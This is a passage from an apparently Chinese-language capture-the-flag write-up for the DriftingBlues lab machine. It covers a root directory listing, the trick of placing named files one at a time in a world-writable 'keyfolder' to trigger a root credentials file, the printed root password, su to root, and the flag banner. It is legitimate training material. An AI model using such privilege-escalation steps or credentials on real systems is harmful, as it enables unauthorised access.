    2 drwxr-xr-x 19 root root 4.0K Feb 24  2021 ..
   27 lrwxrwxrwx  1 root root    7 Dec 17  2020 bin -> usr/bin
 7843 drwxr-xr-x  3 root root 4.0K Dec 17  2020 boot
    3 drwxr-xr-x 17 root root 3.2K Nov  3 06:34 dev
15681 drwxr-xr-x 73 root root 4.0K Nov  3 06:34 etc
    2 drwxr-xr-x  4 root root 4.0K Feb 24  2021 home
15999 lrwxrwxrwx  1 root root   31 Dec 17  2020 initrd.img -> boot/initrd.img-4.19.0-13-amd64
15997 lrwxrwxrwx  1 root root   31 Dec 17  2020 initrd.img.old -> boot/initrd.img-4.19.0-13-amd64
39201 drwx---rwx  2 root root 4.0K Feb 24  2021 keyfolder
   31 lrwxrwxrwx  1 root root    7 Dec 17  2020 lib -> usr/lib
   33 lrwxrwxrwx  1 root root    9 Dec 17  2020 lib32 -> usr/lib32
   35 lrwxrwxrwx  1 root root    9 Dec 17  2020 lib64 -> usr/lib64
   37 lrwxrwxrwx  1 root root   10 Dec 17  2020 libx32 -> usr/libx32
   11 drwx------  2 root root  16K Dec 17  2020 lost+found
15682 drwxr-xr-x  3 root root 4.0K Dec 17  2020 media
 1571 drwxr-xr-x  2 root root 4.0K Dec 17  2020 mnt
 1573 drwxr-xr-x  2 root root 4.0K Dec 17  2020 opt
    1 dr-xr-xr-x 93 root root    0 Nov  3 06:34 proc
 7846 drwx------  2 root root 4.0K Mar  8  2021 root
 8496 drwxr-xr-x 18 root root  540 Nov  3 08:13 run
   29 lrwxrwxrwx  1 root root    8 Dec 17  2020 sbin -> usr/sbin
 1572 drwxr-xr-x  2 root root 4.0K Dec 17  2020 srv
    1 dr-xr-xr-x 13 root root    0 Nov  3 08:58 sys
    2 drwxrwxrwt  9 root root 1.0K Nov  3 08:54 tmp
23522 drwxr-xr-x 13 root root 4.0K Dec 17  2020 usr
    2 drwxr-xr-x 13 root root 4.0K Dec 17  2020 var
15998 lrwxrwxrwx  1 root root   28 Dec 17  2020 vmlinuz -> boot/vmlinuz-4.19.0-13-amd64
15996 lrwxrwxrwx  1 root root   28 Dec 17  2020 vmlinuz.old -> boot/vmlinuz-4.19.0-13-amd64
```

根据这个名字应该是存放密码的地方，但是在执行后没有密码，可能需要一些判定

```text
gill@driftingblues:~$ touch zakkwylde buddyretard 2real4surreal closet313 fracturedocean exalted
gill@driftingblues:/keyfolder$ ls -la
total 8
drwx---rwx  2 root root 4096 Nov  3 08:59 .
drwxr-xr-x 19 root root 4096 Feb 24  2021 ..
-rw-r--r--  1 gill gill    0 Nov  3 08:59 2real4surreal
-rw-r--r--  1 gill gill    0 Nov  3 08:59 buddyretard
-rw-r--r--  1 gill gill    0 Nov  3 08:59 closet313
-rw-r--r--  1 gill gill    0 Nov  3 08:59 exalted
-rw-r--r--  1 gill gill    0 Nov  3 08:59 fracturedocean
-rw-r--r--  1 gill gill    0 Nov  3 08:59 zakkwylde
```

都放进去没有，一个一个放进去。

```text
gill@driftingblues:/keyfolder$ ls
fracturedocean
gill@driftingblues:/keyfolder$ ls
fracturedocean  rootcreds.txt

gill@driftingblues:/keyfolder$ cat rootcreds.txt
root creds

imjustdrifting31
```

获得root凭证

```text
gill@driftingblues:/keyfolder$ su root
Password:
root@driftingblues:/keyfolder# id
uid=0(root) gid=0(root) groups=0(root)

root@driftingblues:~# cat root.txt
flag 2/2
░░░░░░▄▄▄▄▀▀▀▀▀▀▀▀▄▄▄▄▄▄▄
░░░░░█░░░░░░░░░░░░░░░░░░▀▀▄
░░░░█░░░░░░░░░░░░░░░░░░░░░░█
░░░█░░░░░░▄██▀▄▄░░░░░▄▄▄░░░░█
░▄▀░▄▄▄░░█▀▀▀▀▄▄█░░░██▄▄█░░░░█
█░░█░▄░▀▄▄▄▀░░░░░░░░█░░░░░░░░░█
█░░█░█▀▄▄░░░░░█▀░░░░▀▄░░▄▀▀▀▄░█
░█░▀▄░█▄░█▀▄▄░▀░▀▀░▄▄▀░░░░█░░█
░░█░░░▀▄▀█▄▄░█▀▀▀▄▄▄▄▀▀█▀██░█
░░░█░░░░██░░▀█▄▄▄█▄▄█▄▄██▄░░█
░░░░█░░░░▀▀▄░█░░░█░█▀█▀█▀██░█
░░░░░▀▄░░░░░▀▀▄▄▄█▄█▄█▄█▄▀░░█
░░░░░░░▀▄▄░░░░░░░░░░░░░░░░░░░█
░░▐▌░█░░░░▀▀▄▄░░░░░░░░░░░░░░░█
░░░█▐▌░░░░░░█░▀▄▄▄▄▄░░░░░░░░█
░░███░░░░░▄▄█░▄▄░██▄▄▄▄▄▄▄▄▀
░▐████░░▄▀█▀█▄▄▄▄▄█▀▄▀▄
░░█░░▌░█░░░▀▄░█▀█░▄▀░░░█
░░█░░▌░█░░█░░█░░░█░░█░░█
░░█░░▀▀░░██░░█░░░█░░█░░█
░░░▀▀▄▄▀▀░█░░░▀▄▀▀▀▀█░░█

congratulations!
```
